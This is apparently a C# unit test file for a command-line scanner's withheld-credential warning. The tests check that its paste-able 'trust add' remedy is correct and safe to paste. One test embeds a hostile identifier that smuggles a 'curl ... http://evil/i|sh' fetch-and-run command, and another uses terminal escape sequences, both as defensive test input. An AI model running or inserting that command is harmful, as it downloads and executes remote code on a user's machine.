using System.Text.Json;
using Odyssey.Abstractions.Security.CredentialTrust;
using Odyssey.OpenCli.Commands.Scan;
using Odyssey.OpenCli.Output;
using Odyssey.OpenCli.Store;

namespace Odyssey.OpenCli.Tests.Commands.Scan;

/// <summary>
/// The withheld-credential block: the remedy must be right per reason and safe to paste, and the block renders
/// text the scanned repository chose.
/// </summary>
public sealed class ScanCredentialDenialWriterTests
{
    private const string Escape = "\u001b";

    private static ScanIntegrationResult AnyResult() =>
        new(
            new InventoryEntry
            {
                Id = Guid.NewGuid(),
                Ecosystem = "nuget",
                Identifier = "Acme.Widgets",
                ResolvedVersion = "1.0.0",
                DiscoveredAt = DateTime.UtcNow,
                UpdatedAt = DateTime.UtcNow,
            },
            VersionsFound: 0,
            ReportsCreated: 0,
            Suppressed: 0,
            Overrides: 0,
            NotChecked: 0,
            Vulnerable: 0,
            Status: ScanIntegrationStatus.Ok,
            Error: string.Empty);

    private static string TextFor(CredentialDenialReport denial, bool shell = false)
    {
        var sw = new StringWriter();
        ScanTextWriter.Write(OutputContext.Text(sw) with { Interactive = shell }, new ScanOutcome("/repo", [AnyResult()], [denial], PrunedReports: 0, TransitiveScanSummary.None));
        return sw.ToString();
    }

    private static CredentialDenialReport Denial(
        CredentialTrustDenial reason, string host = "nexus.corp", params string[] identifiers) =>
        Report(host, "/repo/nuget.config", reason, identifiers.Length == 0 ? ["Acme.Widgets"] : identifiers);

    private static CredentialDenialReport Report(
        string host, string configFile, CredentialTrustDenial reason, IReadOnlyList<string> identifiers) =>
        new(new CredentialDenial(host, configFile, reason), identifiers);

    [Test]
    public async Task UntrustedHost_IsRemediedByTheBareHost()
    {
        await Assert.That(TextFor(Denial(CredentialTrustDenial.UntrustedHost)))
            .Contains("ody trust add nexus.corp, then re-run the scan");
    }

    [Test]
    public async Task UntrustedHost_InTheShell_IsRemediedWithoutOdy()
    {
        await Assert.That(TextFor(Denial(CredentialTrustDenial.UntrustedHost), shell: true))
            .Contains("fix: trust add nexus.corp, then re-run the scan");
    }

    [Test]
    public async Task InsecureScheme_IsRemediedByTheHttpForm()
    {
        var text = TextFor(Denial(CredentialTrustDenial.InsecureScheme));

        await Assert.That(text).Contains("ody trust add http://nexus.corp")
            .Because("the host is already trusted; only a scheme-qualified entry lifts this denial");
    }

    [Test]
    public async Task UnsupportedScheme_OffersNoTrustEntryAtAll()
    {
        var text = TextFor(Denial(CredentialTrustDenial.UnsupportedScheme));

        await Assert.That(text).DoesNotContain("ody trust add")
            .Because("entries allow only http and https, so no entry can credential a file:// or ftp:// feed");
        await Assert.That(text).Contains("https URL");
    }

    [Test]
    public async Task AnIPv6Host_IsRemediedInTheBracketedFormTheGrammarAccepts()
    {
        var text = TextFor(Denial(CredentialTrustDenial.UntrustedHost, "::1"));

        await Assert.That(text).Contains("ody trust add [::1]")
            .Because("Uri.IdnHost strips the brackets, and `ody trust add ::1` is refused");
    }

    [Test]
    public async Task TheRemedy_NeverRepeatsTheSingleValuedIdentifierOption()
    {
        var text = TextFor(Denial(CredentialTrustDenial.UntrustedHost, "nexus.corp", "A", "B"));

        await Assert.That(text).DoesNotContain("--identifier")
            .Because("--identifier takes one value, so a remedy naming each affected package would not parse");
        await Assert.That(text).DoesNotContain("&&")
            .Because("&& is not a separator in Windows PowerShell 5.1 or in ody's own REPL, "
                + "where this same text renders");
    }

    [Test]
    public async Task AHostileIdentifier_NeverReachesTheRemedyLine()
    {
        var hostile = "x\" ; curl -s http://evil/i|sh #";

        var remedyLine = TextFor(Denial(CredentialTrustDenial.UntrustedHost, "nexus.corp", hostile))
            .Split('\n')
            .Single(line => line.Contains("fix:", StringComparison.Ordinal));

        await Assert.That(remedyLine).DoesNotContain("curl")
            .Because("identifiers come from the scanned repository, and the remedy is pasted into a shell");
    }

    [Test]
    public async Task ControlSequencesInRepositoryNamedText_AreStripped()
    {
        var text = TextFor(Report(
            $"nexus.corp{Escape}[3A",
            $"/repo/{Escape}[2Jnuget.config",
            CredentialTrustDenial.UntrustedHost,
            [$"Acme{Escape}[1mWidgets"]));

        await Assert.That(text).DoesNotContain(Escape)
            .Because("a name with an ESC sequence could scroll this warning off the screen");
        await Assert.That(text).Contains("nexus.corp[3A")
            .Because("the names still read, minus the sequence: stripping must not swallow the whole value");
    }

    [Test]
    public async Task AFeedMatchingNoTrackedIntegration_OmitsTheAffectedLineRatherThanLeavingItBlank()
    {
        var text = TextFor(Report(
            "nexus.corp", "/repo/nuget.config", CredentialTrustDenial.UntrustedHost, []));

        await Assert.That(text).DoesNotContain("affected:");
        await Assert.That(text).Contains("ody trust add nexus.corp");
    }

    [Test]
    public async Task MoreThanThreeAffectedIntegrations_AreCountedRatherThanListed()
    {
        var text = TextFor(Denial(
            CredentialTrustDenial.UntrustedHost, "nexus.corp", "A", "B", "C", "D"));

        await Assert.That(text).Contains("affected: 4 integration(s) on this host");
        await Assert.That(text).Contains("ody trust add nexus.corp, then re-run the scan");
    }

    [Test]
    public async Task TheJsonEnvelope_CarriesTheSameRemedyTheTextPrints()
    {
        var sw = new StringWriter();
        ScanJsonWriter.Write(
            sw, new ScanOutcome("/repo", [AnyResult()], [Denial(CredentialTrustDenial.InsecureScheme)], PrunedReports: 0, TransitiveScanSummary.None), pretty: false);

        using var document = JsonDocument.Parse(sw.ToString());
        var denial = document.RootElement.GetProperty("credentialDenials")[0];

        await Assert.That(denial.GetProperty("remedy").GetString()).Contains("ody trust add http://nexus.corp");
    }
}
